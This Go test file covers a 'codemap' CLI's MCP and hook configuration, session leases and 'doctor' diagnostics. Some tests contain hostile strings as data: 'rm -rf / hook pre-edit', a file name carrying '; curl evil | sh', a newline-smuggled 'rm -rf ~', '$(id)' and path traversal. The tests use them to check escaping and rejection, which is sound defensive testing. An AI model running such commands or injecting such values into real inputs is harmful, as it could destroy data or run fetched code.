package cmd

import (
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"codemap/internal/projectpath"
)

func TestEnsureClaudeMCPPreservesLargeIntegersAndUnknownKeys(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, ".claude.json")
	original := `{
  "bigInt": 9007199254740993,
  "nested": {
    "anotherBig": 1234567890123456789
  },
  "unknownKey": "keep me"
}
`
	if err := os.WriteFile(path, []byte(original), 0o644); err != nil {
		t.Fatal(err)
	}

	changed, err := ensureClaudeMCPWithExecutable(path, filepath.Join(dir, "codemap"), dir)
	if err != nil {
		t.Fatalf("ensureClaudeMCPWithExecutable: %v", err)
	}
	if !changed {
		t.Fatal("expected write to add the codemap server")
	}

	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{"9007199254740993", "1234567890123456789", "keep me", "mcpServers"} {
		if !strings.Contains(string(data), want) {
			t.Fatalf("round-trip lost %q:\n%s", want, data)
		}
	}
	if strings.Contains(string(data), "9007199254740992") {
		t.Fatalf("large integer was float64-mangled:\n%s", data)
	}
}

func TestEnsureHooksPreservesLargeIntegers(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "settings.json")
	if err := os.WriteFile(path, []byte(`{"bigInt": 9007199254740993}`), 0o644); err != nil {
		t.Fatal(err)
	}

	if _, err := ensureClaudeHooksWithExecutable(path, false, filepath.Join(dir, "codemap")); err != nil {
		t.Fatalf("ensureClaudeHooksWithExecutable: %v", err)
	}

	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(data), "9007199254740993") {
		t.Fatalf("large integer was float64-mangled:\n%s", data)
	}
}

func TestWriteFileAtomicReplacesContentWithoutTempResidue(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "config.json")
	if err := os.WriteFile(path, []byte("old"), 0o644); err != nil {
		t.Fatal(err)
	}

	if err := writeFileAtomic(path, []byte("new contents"), 0o644); err != nil {
		t.Fatalf("writeFileAtomic: %v", err)
	}

	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if string(data) != "new contents" {
		t.Fatalf("content = %q, want %q", data, "new contents")
	}
	entries, err := os.ReadDir(dir)
	if err != nil {
		t.Fatal(err)
	}
	for _, entry := range entries {
		if strings.Contains(entry.Name(), ".tmp-") {
			t.Fatalf("temp file left behind: %s", entry.Name())
		}
	}
}

func TestReplaceCodexMCPCommandPreservesCommentsAndUnrelatedTables(t *testing.T) {
	input := `# top-level comment
model = "gpt-5" # inline comment

[unrelated.table]
key = "value # not a comment"

[mcp_servers.codemap]
command = "old-codemap" # keep this note
args = ["mcp"]

[mcp_servers.other]
command = "other-server"
`
	updated, err := replaceCodexMCPCommand([]byte(input), "/abs/codemap", []string{"mcp", "--configured-version", "1.2.3", "--integration", "codex-setup"})
	if err != nil {
		t.Fatalf("replaceCodexMCPCommand: %v", err)
	}
	out := string(updated)
	for _, want := range []string{
		"# top-level comment",
		`model = "gpt-5" # inline comment`,
		"[unrelated.table]",
		`key = "value # not a comment"`,
		`command = "/abs/codemap" # keep this note`,
		"[mcp_servers.other]",
		`command = "other-server"`,
	} {
		if !strings.Contains(out, want) {
			t.Fatalf("surgery lost %q:\n%s", want, out)
		}
	}
	if strings.Contains(out, "old-codemap") {
		t.Fatalf("stale command survived:\n%s", out)
	}
	if !strings.Contains(out, "--configured-version") {
		t.Fatalf("args not replaced:\n%s", out)
	}
}

func TestReplaceCodexMCPCommandRejectsUnsafeShapes(t *testing.T) {
	tests := []struct {
		name  string
		input string
	}{
		{name: "missing table", input: "[mcp_servers.other]\ncommand = \"x\"\n"},
		{name: "multi-line args", input: "[mcp_servers.codemap]\ncommand = \"x\"\nargs = [\n  \"mcp\",\n]\n"},
		{name: "missing args", input: "[mcp_servers.codemap]\ncommand = \"x\"\n"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if _, err := replaceCodexMCPCommand([]byte(tt.input), "/abs/codemap", []string{"mcp"}); err == nil {
				t.Fatal("expected surgery to refuse this shape")
			}
		})
	}
}

func TestTomlCommentIndex(t *testing.T) {
	tests := []struct {
		value string
		want  int
	}{
		{`"a#b" # real`, 6},
		{`'lit#eral'`, -1},
		{`"esc\"#" # after`, 9},
		{`plain`, -1},
		{`# immediate`, 0},
	}
	for _, tt := range tests {
		if got := tomlCommentIndex(tt.value); got != tt.want {
			t.Fatalf("tomlCommentIndex(%q) = %d, want %d", tt.value, got, tt.want)
		}
	}
}

func TestMigrateOwnedHookCommand(t *testing.T) {
	specs := generatedCodexHooks("/abs/path/codemap")
	target := specs[1].Command // pre-edit
	absolute := func(name string) string {
		return quoteHookExecutable(filepath.Join(t.TempDir(), name), runtime.GOOS)
	}

	tests := []struct {
		name     string
		existing string
		want     bool
	}{
		{name: "exact target", existing: target, want: true},
		{name: "legacy bare codemap", existing: "codemap hook pre-edit --agent=codex", want: true},
		{name: "legacy absolute path", existing: absolute("codemap") + " hook pre-edit --agent=codex", want: true},
		{name: "absolute path with integration suffix", existing: absolute("codemap-next") + " hook pre-edit --agent=codex --integration=codex-setup", want: true},
		{name: "windows legacy absolute path", existing: `"C:\Program Files\codemap\codemap.exe" hook pre-edit --agent=codex`, want: true},
		{name: "foreign command", existing: "rm -rf / hook pre-edit", want: false},
		{name: "unrelated hook", existing: "codemap hook session-start --agent=codex", want: false},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			migrated, ok := migrateOwnedHookCommand(tt.existing, target)
			if ok != tt.want {
				t.Fatalf("migrateOwnedHookCommand(%q) ok = %v, want %v", tt.existing, ok, tt.want)
			}
			if ok && migrated != target {
				t.Fatalf("migrated = %q, want %q", migrated, target)
			}
		})
	}
}

func TestUpdateSessionLeaseTracksActiveSessionsAndPrunesStale(t *testing.T) {
	root := t.TempDir()
	now := time.Now()

	var count int
	if err := updateSessionLease(root, "session-a", true, now, func(active int) { count = active }); err != nil {
		t.Fatalf("updateSessionLease(start a): %v", err)
	}
	if count != 1 {
		t.Fatalf("active count after first start = %d, want 1", count)
	}

	if err := updateSessionLease(root, "session-b", true, now, func(active int) { count = active }); err != nil {
		t.Fatalf("updateSessionLease(start b): %v", err)
	}
	if count != 2 {
		t.Fatalf("active count after second start = %d, want 2", count)
	}

	// Age session-b's lease past the TTL; the next update must reclaim it.
	leaseDir := filepath.Join(projectpath.ProjectRuntimeDir(root), "sessions")
	entries, err := os.ReadDir(leaseDir)
	if err != nil {
		t.Fatal(err)
	}
	stale := now.Add(-sessionLeaseTTL - time.Hour)
	for _, entry := range entries {
		if err := os.Chtimes(filepath.Join(leaseDir, entry.Name()), stale, stale); err != nil {
			t.Fatal(err)
		}
	}
	if err := updateSessionLease(root, "session-a", true, now, func(active int) { count = active }); err != nil {
		t.Fatalf("updateSessionLease(refresh a): %v", err)
	}
	if count != 1 {
		t.Fatalf("active count after stale prune = %d, want 1 (only refreshed lease)", count)
	}

	if err := updateSessionLease(root, "session-a", false, now, func(active int) { count = active }); err != nil {
		t.Fatalf("updateSessionLease(stop a): %v", err)
	}
	if count != 0 {
		t.Fatalf("active count after stop = %d, want 0", count)
	}
}

func TestUpdateSessionLeaseReclaimsStaleLock(t *testing.T) {
	root := t.TempDir()
	lockPath := filepath.Join(projectpath.ProjectRuntimeDir(root), "sessions.lock")
	if err := os.MkdirAll(lockPath, 0o700); err != nil {
		t.Fatal(err)
	}
	stale := time.Now().Add(-sessionLockStaleAfter - time.Minute)
	if err := os.Chtimes(lockPath, stale, stale); err != nil {
		t.Fatal(err)
	}

	var count int
	if err := updateSessionLease(root, "session-a", true, time.Now(), func(active int) { count = active }); err != nil {
		t.Fatalf("updateSessionLease should reclaim a stale lock: %v", err)
	}
	if count != 1 {
		t.Fatalf("active count = %d, want 1", count)
	}
	if _, err := os.Stat(lockPath); !os.IsNotExist(err) {
		t.Fatal("lock directory should be released after the update")
	}
}

func TestValidateCodexHookTrust(t *testing.T) {
	trustedEntry := func() codexHooksListEntry {
		entry := codexHooksListEntry{}
		for _, spec := range recommendedCodexHooks {
			entry.Hooks = append(entry.Hooks, codexHookMetadata{
				Command:     spec.Command,
				EventName:   strings.ToLower(spec.Event[:1]) + spec.Event[1:],
				Enabled:     true,
				HandlerType: "command",
				TrustStatus: "trusted",
			})
		}
		return entry
	}

	tests := []struct {
		name    string
		mutate  func(*codexHooksListEntry)
		wantErr string
	}{
		{name: "all trusted", mutate: func(*codexHooksListEntry) {}, wantErr: ""},
		{
			name: "session-stop still on the per-turn Stop event",
			mutate: func(entry *codexHooksListEntry) {
				for i := range entry.Hooks {
					if entry.Hooks[i].EventName == "sessionEnd" {
						entry.Hooks[i].EventName = "stop"
					}
				}
			},
			wantErr: "missing",
		},
		{
			name:    "disabled hook",
			mutate:  func(entry *codexHooksListEntry) { entry.Hooks[0].Enabled = false },
			wantErr: "disabled",
		},
		{
			name:    "untrusted hook",
			mutate:  func(entry *codexHooksListEntry) { entry.Hooks[1].TrustStatus = "untrusted" },
			wantErr: "untrusted",
		},
		{
			name:    "missing hook",
			mutate:  func(entry *codexHooksListEntry) { entry.Hooks = entry.Hooks[1:] },
			wantErr: "missing",
		},
		{
			name: "codex-reported error",
			mutate: func(entry *codexHooksListEntry) {
				entry.Errors = append(entry.Errors, codexHookError{Message: "hooks file invalid", Path: "/tmp/hooks.json"})
			},
			wantErr: "hooks file invalid",
		},
	}

	original := doctorCodexHooksProbe
	t.Cleanup(func() { doctorCodexHooksProbe = original })

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			entry := trustedEntry()
			tt.mutate(&entry)
			doctorCodexHooksProbe = func(string) (codexHooksListEntry, error) {
				return entry, nil
			}
			err := validateCodexHookTrust(t.TempDir())
			if tt.wantErr == "" {
				if err != nil {
					t.Fatalf("expected trust validation to pass, got: %v", err)
				}
				return
			}
			if err == nil || !strings.Contains(err.Error(), tt.wantErr) {
				t.Fatalf("error = %v, want substring %q", err, tt.wantErr)
			}
		})
	}
}

func TestRunDoctorReportsUnconfiguredProject(t *testing.T) {
	originalLook := doctorLookPath
	originalGOOS := doctorRuntimeGOOS
	originalCandidates := doctorDesktopCodexCandidates
	originalVersionProbe := doctorRuntimeVersionProbe
	originalWindowsCandidates := doctorWindowsBundledCodexCLICandidates
	t.Cleanup(func() {
		doctorLookPath = originalLook
		doctorRuntimeGOOS = originalGOOS
		doctorDesktopCodexCandidates = originalCandidates
		doctorRuntimeVersionProbe = originalVersionProbe
		doctorWindowsBundledCodexCLICandidates = originalWindowsCandidates
	})

	for _, tt := range []struct {
		name              string
		goos              string
		cliName           string
		desktopBundle     string
		windowsDesktop    bool
		wantVersionProbes int
		want              []string
		absent            []string
	}{
		{
			name: "neither",
			goos: "darwin",
			want: []string{"MISS project config", "no supported coding agent", "need attention"},
		},
		{
			name:    "CLI only",
			goos:    "darwin",
			cliName: "codex",
			want:    []string{"MISS project config", "OK   Codex executable is installed", "need attention"},
			absent:  []string{"no supported coding agent", "Codex Desktop runtime"},
		},
		{
			name:              "ChatGPT Desktop only",
			goos:              "darwin",
			desktopBundle:     "ChatGPT.app",
			wantVersionProbes: 1,
			want:              []string{"MISS project config", "OK   Codex Desktop runtime", "ChatGPT.app/Contents/Resources/codex", "need attention"},
			absent:            []string{"no supported coding agent", "Codex CLI runtime"},
		},
		{
			name:              "CLI and Codex Desktop",
			goos:              "darwin",
			cliName:           "codex",
			desktopBundle:     "Codex.app",
			wantVersionProbes: 2,
			want:              []string{"MISS project config", "OK   Codex executable is installed", "OK   Codex CLI runtime", "OK   Codex Desktop runtime", "Codex.app/Contents/Resources/codex", "need attention"},
			absent:            []string{"no supported coding agent"},
		},
		{
			name:          "Linux ignores Desktop",
			goos:          "linux",
			desktopBundle: "ChatGPT.app",
			want:          []string{"MISS project config", "no supported coding agent", "need attention"},
			absent:        []string{"Codex Desktop runtime"},
		},
		{
			name:              "Windows Desktop only",
			goos:              "windows",
			windowsDesktop:    true,
			wantVersionProbes: 1,
			want:              []string{"MISS project config", "OK   Codex Desktop app", "ChatGPT.exe", "OK   Codex Desktop runtime", "OpenAI.Codex_", "resources/codex.exe", "need attention"},
			absent:            []string{"no supported coding agent", "Codex CLI runtime"},
		},
	} {
		t.Run(tt.name, func(t *testing.T) {
			if tt.desktopBundle != "" && tt.goos == "darwin" && runtime.GOOS == "windows" {
				t.Skip("windows: permanent: the simulated macOS desktop binary needs an exec bit, and Go never reports one on Windows")
			}
			root := t.TempDir()
			home := t.TempDir()
			t.Setenv("HOME", home)
			t.Setenv("USERPROFILE", home)
			t.Setenv("USERPROFILE", home)
			t.Setenv("PATH", t.TempDir())

			doctorLookPath = func(name string) (string, error) {
				if name == "codex" && tt.cliName != "" {
					return filepath.Join(root, tt.cliName), nil
				}
				return "", os.ErrNotExist
			}
			doctorRuntimeGOOS = tt.goos
			doctorDesktopCodexCandidates = nil
			doctorWindowsBundledCodexCLICandidates = func() []string { return nil }
			if tt.desktopBundle != "" {
				desktop := filepath.Join(t.TempDir(), tt.desktopBundle, "Contents", "Resources", "codex")
				if err := os.MkdirAll(filepath.Dir(desktop), 0o755); err != nil {
					t.Fatal(err)
				}
				if err := os.WriteFile(desktop, []byte("#!/bin/sh\n"), 0o755); err != nil {
					t.Fatal(err)
				}
				doctorDesktopCodexCandidates = []string{desktop}
			}
			if tt.windowsDesktop {
				appRoot := filepath.Join(t.TempDir(), "WindowsApps", "OpenAI.Codex_26.721.4979.0_x64__futurepublisher", "app")
				app := filepath.Join(appRoot, "ChatGPT.exe")
				desktop := filepath.Join(appRoot, "resources", "codex.exe")
				if err := os.MkdirAll(filepath.Dir(desktop), 0o755); err != nil {
					t.Fatal(err)
				}
				if err := os.WriteFile(app, []byte("desktop"), 0o644); err != nil {
					t.Fatal(err)
				}
				if err := os.WriteFile(desktop, []byte("codex"), 0o644); err != nil {
					t.Fatal(err)
				}
				doctorWindowsBundledCodexCLICandidates = func() []string { return []string{desktop} }
			}
			var versionProbes []string
			doctorRuntimeVersionProbe = func(path string) (string, error) {
				versionProbes = append(versionProbes, path)
				return "test", nil
			}

			var code int
			out := captureOutput(func() { code = RunDoctor([]string{root}, ".") })
			if code != 1 {
				t.Fatalf("RunDoctor exit code = %d, want 1 for unconfigured project\n%s", code, out)
			}
			for _, want := range tt.want {
				if !strings.Contains(out, filepath.FromSlash(want)) {
					t.Fatalf("expected %q in doctor output:\n%s", want, out)
				}
			}
			for _, absent := range tt.absent {
				if strings.Contains(out, absent) {
					t.Fatalf("did not expect %q in doctor output:\n%s", absent, out)
				}
			}
			if len(versionProbes) != tt.wantVersionProbes {
				t.Fatalf("version probes = %d, want %d", len(versionProbes), tt.wantVersionProbes)
			}
		})
	}
}

func TestRunDoctorReportsMissingLocalCodemapIgnore(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	root := makeGitRepo(t)
	if err := os.MkdirAll(filepath.Join(root, ".codemap"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(root, ".codemap", "config.json"), []byte("{}\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	var code int
	out := captureOutput(func() { code = RunDoctor([]string{root}, ".") })
	if code == 0 {
		t.Fatalf("RunDoctor exit code = 0, want missing local ignore to fail\n%s", out)
	}
	if !strings.Contains(out, "MISS local Codemap ignore") {
		t.Fatalf("expected missing local-ignore diagnosis, got:\n%s", out)
	}
}

func TestDiscoverWindowsBundledCodexCLICandidates(t *testing.T) {
	programFiles := t.TempDir()
	t.Setenv("ProgramFiles", programFiles)
	candidate := filepath.Join(programFiles, "WindowsApps", "OpenAI.Codex_26.721.4979.0_x64__futurepublisher", "app", "resources", "codex.exe")
	if err := os.MkdirAll(filepath.Dir(candidate), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(candidate, []byte("desktop"), 0o644); err != nil {
		t.Fatal(err)
	}

	candidates := discoverWindowsBundledCodexCLICandidates()
	if len(candidates) != 1 || candidates[0] != candidate {
		t.Fatalf("candidates = %q, want [%q]", candidates, candidate)
	}
}

func TestDetectInstalledAgentsUsesHomeMarkers(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	t.Setenv("USERPROFILE", home)
	t.Setenv("PATH", t.TempDir())

	claude, codex := detectInstalledAgents()
	if claude || codex {
		t.Fatalf("detection = (%v, %v), want none on empty home", claude, codex)
	}

	if err := os.MkdirAll(filepath.Join(home, ".claude"), 0o755); err != nil {
		t.Fatal(err)
	}
	claude, codex = detectInstalledAgents()
	if !claude || codex {
		t.Fatalf("detection = (%v, %v), want claude only", claude, codex)
	}

	if err := os.MkdirAll(filepath.Join(home, ".codex"), 0o755); err != nil {
		t.Fatal(err)
	}
	claude, codex = detectInstalledAgents()
	if !claude || !codex {
		t.Fatalf("detection = (%v, %v), want both", claude, codex)
	}
}

func TestRunDoctorReportsLocalCodemapIgnorePresent(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	root := makeGitRepo(t)
	if err := os.Mkdir(filepath.Join(root, ".codemap"), 0o755); err != nil {
		t.Fatal(err)
	}
	reportEnsureIgnored(io.Discard, root)
	out := captureOutput(func() { RunDoctor([]string{root}, ".") })
	if !strings.Contains(out, "OK   local Codemap ignore: machine state ignored via .codemap/.gitignore") {
		t.Fatalf("expected OK local-ignore diagnosis, got:\n%s", out)
	}
	if strings.Contains(out, "MISS local Codemap ignore") {
		t.Fatalf("unexpected MISS local-ignore diagnosis:\n%s", out)
	}
}

// TestRunDoctorReportsOKWhenTrackedIgnoreIsEffective locks in the maintainer
// case: .codemap/ ignored by a tracked .gitignore (no local exclude entry)
// must be reported OK, since the effective configuration is what matters.
func TestRunDoctorReportsOKWhenTrackedIgnoreIsEffective(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	root := makeGitRepo(t)
	if err := os.WriteFile(filepath.Join(root, ".gitignore"), []byte("node_modules/\n.codemap/\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Mkdir(filepath.Join(root, ".codemap"), 0o755); err != nil {
		t.Fatal(err)
	}

	out := captureOutput(func() { RunDoctor([]string{root}, ".") })
	if !strings.Contains(out, "OK   local Codemap ignore: machine state ignored via .gitignore:2:.codemap/") {
		t.Fatalf("expected effective-ignore OK, got:\n%s", out)
	}
	if strings.Contains(out, "MISS local Codemap ignore") {
		t.Fatalf("unexpected MISS local-ignore diagnosis:\n%s", out)
	}
}

// The helper must fail the check (not panic) when git cannot answer at all,
// e.g. when the root is not a repository.
func TestDoctorCheckLocalCodemapIgnoreFailsWhenGitUnavailable(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	root := t.TempDir()
	if err := os.Mkdir(filepath.Join(root, ".codemap"), 0o755); err != nil {
		t.Fatal(err)
	}
	failures := 0
	out := captureOutput(func() { doctorCheckLocalCodemapIgnore(root, &failures) })
	if failures != 1 {
		t.Fatalf("failures = %d, want 1", failures)
	}
	if !strings.Contains(out, "MISS local Codemap ignore") {
		t.Fatalf("expected MISS local-ignore diagnosis, got:\n%s", out)
	}
}

// TestRunDoctorReportsTrackedCodemapState locks in the doctor line for
// .codemap/ files that are already committed: an ignore rule cannot hide
// them, so doctor names the count and the git command that removes them
// from the index (issue #184).
func TestRunDoctorReportsTrackedCodemapState(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	root := makeRepoOnBranch(t, "main")
	if err := os.MkdirAll(filepath.Join(root, ".codemap"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(root, ".codemap", "config.json"), []byte("{}\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	runGitTestCmd(t, root, "add", "-f", ".codemap")
	runGitTestCmd(t, root, "-c", "user.name=Test", "-c", "user.email=test@example.com", "commit", "-q", "-m", "commit config")

	out := captureOutput(func() { RunDoctor([]string{root}, ".") })
	if !strings.Contains(out, "OK   tracked codemap state: no machine-state files under .codemap/ are committed") {
		t.Fatalf("a committed config.json is not machine state, got:\n%s", out)
	}

	// Legacy repo: an older codemap left state.json committed beside config.json,
	// and the user committed files of their own there too.
	for _, name := range []string{"state.json", "a b.json", "-rf"} {
		if err := os.WriteFile(filepath.Join(root, ".codemap", name), []byte("{}\n"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	runGitTestCmd(t, root, "add", "-f", ".codemap")
	runGitTestCmd(t, root, "-c", "user.name=Test", "-c", "user.email=test@example.com", "commit", "-q", "-m", "track codemap state")
	// ...and untracked leftovers nothing reads any more.
	for _, name := range []string{"hubs.txt", "projects/abc/handoff.latest.json", "notes/mine.txt"} {
		path := filepath.Join(root, ".codemap", filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte("{}\n"), 0o644); err != nil {
			t.Fatal(err)
		}
	}

	var code int
	out = captureOutput(func() { code = RunDoctor([]string{root}, ".") })
	if code == 0 {
		t.Fatalf("RunDoctor exit code = 0, want tracked state to fail\n%s", out)
	}
	for _, want := range []string{
		"MISS tracked codemap state: 1 machine-state file(s) under .codemap/ are committed:",
		"  (file names, not commands)\n  .codemap/state.json\n",
		"  untrack with: git rm --cached -- .codemap/state.json\n",
		"NOTE leftover codemap state: 2 file(s) under .codemap/ from an older codemap are no longer used and are safe to delete:\n" +
			"  (file names, not commands)\n  .codemap/hubs.txt\n  .codemap/projects/abc/handoff.latest.json\n",
		"NOTE unrecognised files in .codemap/ (not touched by codemap): 3\n  (file names, not commands)\n  .codemap/-rf\n  .codemap/a\\x20b.json\n  .codemap/notes/mine.txt\n",
		"OK   state dir: ",
	} {
		if !strings.Contains(out, want) {
			t.Fatalf("expected %q in tracked-state diagnosis, got:\n%s", want, out)
		}
	}
	if strings.Contains(out, "config.json\"") || strings.Contains(out, "git rm -r") || strings.Contains(out, "by hand") {
		t.Fatalf("untrack report must name only machine state:\n%s", out)
	}
}

// Tracked names are repo-controlled: a hostile one is listed as quoted data
// and never reaches the printed command line.
func TestTrackedStateDetailKeepsHostileNamesOutOfTheCommand(t *testing.T) {
	hostile := []string{
		".codemap/x; curl evil | sh",
		".codemap/state.json\nrm -rf ~",
		".codemap/$(id)",
		".codemap/projects/../../etc",
		".codemap/handoff.a b.json",
	}
	out := trackedStateDetail(append([]string{".codemap/hubs.txt"}, hostile...))
	var command string
	for _, line := range strings.Split(out, "\n") {
		if strings.Contains(line, "git rm") {
			command = line
		}
	}
	if command != "  untrack with: git rm --cached -- .codemap/hubs.txt" {
		t.Fatalf("command line = %q\nfull output:\n%s", command, out)
	}
	for _, escaped := range []string{
		`  .codemap/x\x3b\x20curl\x20evil\x20\x7c\x20sh` + "\n",
		`  .codemap/state.json\x0arm\x20-rf\x20\x7e` + "\n",
		`  .codemap/\x24\x28id\x29` + "\n",
		"  .codemap/projects/../../etc\n",
		`  .codemap/handoff.a\x20b.json` + "\n",
	} {
		if !strings.Contains(out, escaped) {
			t.Fatalf("hostile name not listed as escaped data %q:\n%s", escaped, out)
		}
	}
	if strings.ContainsAny(strings.ReplaceAll(out, "(file names, not commands)", ""), "$;|~\"") {
		t.Fatalf("a shell metacharacter reached the output:\n%s", out)
	}
}
